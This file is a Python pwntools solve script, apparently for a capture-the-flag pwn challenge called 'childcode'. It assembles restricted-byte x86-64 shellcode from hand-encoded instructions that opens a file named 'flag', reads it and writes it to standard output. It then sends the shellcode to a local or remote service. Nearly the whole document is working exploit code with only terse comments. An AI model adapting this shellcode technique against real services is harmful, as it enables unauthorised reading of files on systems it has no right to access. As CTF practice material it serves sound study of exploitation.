from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./childcode"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def pb(hexs):
    return bytes.fromhex(hexs)

'''
payload += pb('466469c300000000') # imul eax, ebx, 0
payload += pb('464669c300000000') # imul r8d, ebx, 0
payload += pb('64f04b8700') # lock xchg qword ptr fs:[r8], rax
payload += pb('4b4664ff00') # inc dword ptr fs:[rax]
payload += pb('46640f05') # syscall
payload += pb('644b8737') # xchg qword ptr fs:[r15], rsi
payload += pb('644b87aa00000000') # xchg qword ptr fs:[r10], rbp
payload += pb('4b91') # xchg r9, rax
payload += pb('464b6450') # push rax
payload += pb('415a') # pop r10
payload += pb('415f') # pop r15
payload += pb('465f') # pop rdi
payload += pb('465a') # pop rdx
'''

push_rax = pb('464b6450') # push rax
pop_r15 = pb('415f') # pop r15
pop_r10 = pb('415a') # pop r10
pop_rdi = pb('465f') # pop rdi
pop_rdx = pb('465a') # pop rdx
syscall = pb('0f05') # syscall

def set_pos_eax(val):
    payload = pb('466469c300000000')  # imul eax, ebx, 0
    payload += pb('644b05') + p((val // 5) * 5, 32) # add rax, (val//5) * 5
    payload += pb('464669c300000000') # imul r8d, ebx, 0
    payload += pb('64f04b8700')  # lock xchg qword ptr fs:[r8], rax
    payload += pb('466469c300000000')  # imul eax, ebx, 0
    for i in range(val - ((val // 5) * 5)):
        payload += pb('4b4664ff00')  # inc dword ptr fs:[rax]
    payload += pb('64f04b8700')  # lock xchg qword ptr fs:[r8], rax
    return payload

def set_neg_eax(val):
    payload = pb('466469c300000000')  # imul eax, ebx, 0
    payload += pb('4b4b2d') + p((val // 5) * 5, 32) # sub rax, (val//5) * 5
    for i in range(val - ((val // 5) * 5)):
        payload += pb('4b64ffc8')  # dec eax
    return payload

def mov_rdi_rax():
    payload = b''
    payload += pb('464b6450') # push rax
    payload += pb('41465f') # pop rdi
    return payload

def mov_rdx_rax():
    payload = b''
    payload += pb('464b6450') # push rax
    payload += pb('41465a') # pop rdx
    return payload

def mov_r10_rax():
    payload = b''
    payload += pb('464b6450') # push rax
    payload += pb('41415a') # pop r10
    return payload

def mov_r15_rax():
    payload = b''
    payload += pb('464b6450') # push rax
    payload += pb('41415f') # pop r15
    return payload

def xchg_rax_rsp():
    payload = b''
    payload += pb('4b96') # xchg r14, rax
    payload += pb('4b87e6') # xchg r14, rsp
    return payload

def get_rsp():
    payload = b''
    payload += pb('464669c300000000') # imul r8d, ebx, 0
    payload += pb('644b87a000000000') # xchg qword ptr fs:[r8], rsp
    return payload

def main():
    payload = b''
    payload += get_rsp()
    payload += set_pos_eax(0x10)
    payload += mov_r10_rax()
    payload += pb('644b87aa00000000') # xchg qword ptr fs:[r10], rbp
    payload += pop_r15 * 10
    payload += pb('466469c300000000')  # imul eax, ebx, 0
    payload += pb('0569696464') # add eax, 0x64646969
    payload += pb('05FF00FF00') # add eax, 0x00FF00FF
    payload += pb('05FF00FF00') # add eax, 0x00FF00FF
    payload += pb('05FF00FF00') # add eax, 0x00FF00FF
    payload += push_rax
    payload += pb('466469c300000000')  # imul eax, ebx, 0
    payload += mov_r10_rax()
    payload += mov_r15_rax()
    payload += pb('644b87aa00000000') # xchg qword ptr fs:[r10], rbp
    payload += pb('464669c300000000') # imul r8d, ebx, 0
    payload += pb('64f04b8700') # lock xchg qword ptr fs:[r8], rax
    payload += pb('644b05') + p(0x46, 32) # add rax, 0x46
    payload += pb('64f04b8700') # lock xchg qword ptr fs:[r8], rax
    for i in range(2):
        payload += pb('4b4664ff00') # inc dword ptr fs:[rax]
    # openat(-100, "flag", 0, 0)
    payload += pb('644b8737') # xchg qword ptr fs:[r15], rsi
    payload += set_neg_eax(100)
    payload += mov_rdi_rax()
    payload += pb('466469c300000000')  # imul eax, ebx, 0
    payload += mov_rdx_rax()
    payload += set_pos_eax(0x101)
    payload += syscall

    # sys pread
    payload += mov_rdi_rax()
    payload += set_pos_eax(0x100)
    payload += mov_rdx_rax()
    payload += set_pos_eax(0x11)
    payload += syscall

    # Building vector string to puts
    payload += pop_r15 * 8
    payload += set_pos_eax(0x100)
    payload += push_rax
    payload += pb('644b8737') # xchg qword ptr fs:[r15], rsi
    payload += pb('64f04b8700') # lock xchg qword ptr fs:[r8], rax
    payload += push_rax
    payload += pb('64f04b8700') # lock xchg qword ptr fs:[r8], rax
    payload += pb('466469c300000000')  # imul eax, ebx, 0
    for i in range(0x30):
        payload += pb('4b4664ff00') # inc dword ptr fs:[rax]
    payload += pb('644b8737') # xchg qword ptr fs:[r15], rsi
    payload += set_pos_eax(1)
    payload += mov_rdi_rax()
    payload += mov_rdx_rax()
    payload += set_pos_eax(0x14)
    # writev(1, vec, 1)
    payload += syscall
    sla(b'codelen: ', str(len(payload)).encode())
    print(hex(len(payload)))
    sa(b'code: ', payload)
    check()

if __name__ == "__main__":
    main()
